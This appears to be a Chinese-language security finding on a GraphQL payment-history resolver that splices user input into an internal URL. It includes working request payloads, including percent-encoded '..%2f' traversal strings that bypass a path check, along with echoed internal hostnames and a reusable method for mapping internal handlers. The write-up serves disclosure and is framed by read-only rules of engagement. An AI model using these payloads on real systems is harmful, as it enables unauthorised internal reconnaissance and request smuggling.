# GraphQL transactionPaymentHistory：transactionId 直拼内网 URL + 错误体回显内部 payment 服务拓扑

## 0. 结论与定级

- `query transactionPaymentHistory(transactionId: String!)` 把用户值**原样拼进内网 URL**
  `http://platform-api-proxy/payment/brands/transactions/{id}`，400 错误体逐字回显**构造后的完整 URL**。
- 泄露：内部服务名 `platform-api-proxy`、payment 服务的品牌级路由前缀 `/payment/brands/{brand}/transactions/{transactionId}`、以及 brand 维度内网 API 拓扑。
- 含空格的畸形片段会**真实作为出站 GET 发出**（`http_client.client_error (GET:http://...)`）⇒ 确认这是"路径插值 → 内网请求"的执行点，不只是字符串报错。
- `..` / 含 `/` 的穿越形态被 `Unsafe path segment` **前置拦截**（防护在位）⇒ 未取得任何内网数据、未跨 brand、未读他人交易。定 **medium**。

### 0.1 第二轮增量：集合级 handler 已注册 oracle（path rewrite 后出现独立错误族）

百分号编码绕过 `..` 的字面校验后，`transactionId` 可把内网请求改写到 `/payment/brands/deposits`
与 `/payment/brands/payouts` 两个**集合级**路径，返回此前未知的错误族
`payment.transaction.request`（400 / 233B / sha16=61bd0f9c3bd7426c，6 次重复恒定），
与既有三条骨架逐字节可分 ⇒ 这两个资金收付集合 handler 已注册且会把请求送进 transaction request 解析层。

**仍未取得任何记录/余额/交易数据，未执行写。**

## 1. 前置条件

- 一个**任意已注册普通玩家会话**：`Cookie: paseto=<...>; auth-token=<...>`。该站注册链宽松，"认证级"≈"任何能上网的人"。
- 信道需通过目标地域校验，否则回 `403 / 55B` "does not accept visitors from your region"。
- 全程**只读**查询，无任何 mutation。

## 2. 门禁（同轮 5/5 全绿，排除 WAF 伪造 200）

```bash
GET  /api/healthz                        # 200 / 2B  "ok"
POST /graphql {"query":"{__typename}"}   # 200 / 31B
POST /graphql {"query":"{__zzNoField9125x}"}  # 400 Cannot query field（校验层活跃）
POST /graphql {"query":"{payoutMethods{__typename}}"}}  # 无 Cookie → 401 / 167B category=security
# 会话自证：query{profileInfo{playerId}} → 200，playerId 与本次使用账号一致
```

会话自证另一形态：`query{user{... on Player{id roles}}}` → 200，`roles=[ROLE_USER,ROLE_PLAYER]`。

## 3. 先定参数名（零执行，纯校验期）

```graphql
{"query":"query{transactionPaymentHistory(__zzArgN:1){__typename}}"}
```

→ `400 Unknown argument "__zzArgN" on field "transactionPaymentHistory"`，反解出唯一参数 `transactionId: String!`。

## 4. 骨架校准（三条，缺一即停）

| transactionId | 期望回显 |
|---|---|
| `"1"` | 400 / 233B `payment.transaction.unknown`（sha16=725…a294b66738） |
| `"..%2fbrands"` | 400 / 218B `unknown_path`（sha16=543f23b7acc509ba） |
| `"..%2f..%2f..%2fpayment%2fbrands%2ftransactions%2f1%2fconfirm"` | 400 / 399B `payment.transaction.preprocessing_failed` |

三条骨架是用来「读错误族」的标尺：任何新形态只要与三者逐字节不同，才算新增事实。

## 5. 漏洞本体 A：内网 URL 回显 + 真出站

```http
POST /graphql
Cookie: paseto=<own>; auth-token=<own>
Content-Type: application/json

{"query":"query($id:String!){transactionPaymentHistory(transactionId:$id){__typename}}","variables":{"id":"<PAYLOAD>"}}
```

| # | transactionId | 回显 | 判据 |
|---|---|---|---|
| ① | `""`（空串） | 400 / 164B `Empty path segment in "http://platform-api-proxy/payment/brands/transactions/".` | 内部服务名 + 路由前缀直读 |
| ② | `..` | 400 / 167B `Unsafe path segment ...` | 穿越被拦（防护在位） |
| ③ | `1/../../brands` | 400 / 182B `Unsafe path segment ...` | 同上 |
| ④ | `1?x=1` | 400 / 233B `payment.transaction.unknown` | 问号起被当查询串 |
| ⑤ | `1 state`（含空格） | 400 / 167B `http_client.client_error (GET:http://platform-api-proxy/payment/brands/transactions/1 state)` | **畸形片段穿过校验并被真实发出** |

最关键证据是 ①（服务名/拓扑）与 ⑤（真实出站）。

## 6. 漏洞本体 B：集合级 handler 存在性 oracle（百分号编码绕 '..' 字面校验）

```http
POST /graphql
Cookie: paseto=<own>; auth-token=<own>
Content-Type: application/json

{"query":"query TPH($id:String!){transactionPaymentHistory(transactionId:$id){__typename}}",
 "variables":{"id":"..%2f..%2f..%2fpayment%2fbrands%2fpayouts"}}
```

响应（6 次复现恒定）：

```http
HTTP/1.1 400 Bad Request
{"errors":[{"message":"payment.transaction.request","locations":[{"line":1,"column":24}],
"path":["transactionPaymentHistory"],
"extensions":{"category":"GinApi","code":"E_GFR_SYSTEM_ERROR"}}],
"data":{"transactionPaymentHistory":null}}
```
→ 233B / sha16=`61bd0f9c3bd7426c`

同文档换 `..%2f..%2f..%2fpayment%2fbrands%2fdeposits` → **逐字节同 sha**（两个集合 handler 都已注册）。
追加 `?limit=1`、`?limit=1&offset=0`、`?brand=8` 均**不改变骨架**（说明是集合级 handler 而非单资源解析）。

### 阴性对照（必做，14 条）

`brands/{transactions,deposits,payouts,withdrawals,refunds,credits,topups}/1`、
`payment/{transactions,deposits,payouts}/1`、`brands/8/{transactions,deposits,payouts}/1`
及尾斜杠/父级变体 → **全部 400 / 218B `unknown_path`（sha16=543f23b7acc509ba）**。
`/payment/brands/transactions/1` 回既有 233B `payment.transaction.unknown`（已被 `"1"` 基线覆盖）。

判据：**新骨架必须与 3 条校准骨架 + 全部负对照逐字节不同**，否则只是路径没命中而已。

## 7. 守卫层级

| 形态 | 回显 |
|---|---|
| 真匿名（变量/内联各一次） | 401 / 222B `{"message":"You need to be logged to access this field","path":["transactionPaymentHistory"],"extensions":{"category":"security"}}` |
| 带普通玩家会话 | 进入业务层，400 + 内网 URL 回显 / 集合 handler 错误族 |

⇒ **认证级**守卫：任何自建普通玩家账号均可触发。

## 8. 判据 / 证伪条件

成立需同时看到：
1. 畸形值回显完整内网 URL（含内部主机名）；
2. `..` 类穿越被 `Unsafe path segment` 明确拦截；
3. 空格形态回 `http_client.client_error (GET:http://...)`（请求真被发出）；
4. （集合 oracle 部分）两个集合路径回独立骨架 `payment.transaction.request`，且负对照全为 `unknown_path`。

**证伪条件**（任一满足则本条须改写/撤销）：
- 重放任一畸形值只回统一兜底错误，无任何 URL/内网主机名回显；
- 集合路径回 218B `unknown_path`，或与 `"1"` 的 233B `payment.transaction.unknown` 逐字节同形；
- `..` 形态能成功穿越到 `/payment/brands` 并**返回数据** ⇒ 升级为 high/critical。

## 9. 失败常见原因

| 现象 | 原因 |
|---|---|
| 401 category=security | Cookie 没带上 / paseto 过期（本接口用 **Cookie paseto**，联邦子图才是 `X-Paseto` 头） |
| 400 `Unknown argument` | 参数名写错，必须 `transactionId` |
| 400 Cannot query field | 该环境没有这个根字段（版本/子图不同） |
| 400 `payment.transaction.unknown` | 值被当合法路径段发出后内部 404，属"请求已发出"的正常结果 |
| 全是 218B `unknown_path` | 目标路径不在内网路由表；换路径族，不要当漏洞 |
| 403/55B region | 出口地域不符，换允许地域出口 |
| 200 但不是 JSON | 落到 WAF/边缘页，先复跑 §2 门禁 |

## 10. 纪律

只打主站；只用自有会话；零写操作；`transactionId` 只用空串、`..`、`1?x=1`、`1 state`、`1/../../brands`、百分号编码的集合路径与非存在伪 UUID，**不提交任何真实第三方交易号**；不主动访问回显里的 `platform-api-proxy`。

## 11. 复用价值

两个独立可迁移的手法：
1. **内网 URL 回显**：任何「参数拼 URL」的 resolver，优先试空串/含空格/`?` —— 空串常直接吐出内部服务名与路由前缀，含空格常触发 `http_client.client_error` 证明真出站。
2. **handler 存在性 oracle**：先建 3 条已知骨架当标尺，再用百分号编码的 `..%2f` 改写路径族枚举内部集合级 handler；命中 = 出现**逐字节不同**的新错误族，未命中 = 回落 `unknown_path`。这是零数据的内部路由测绘法。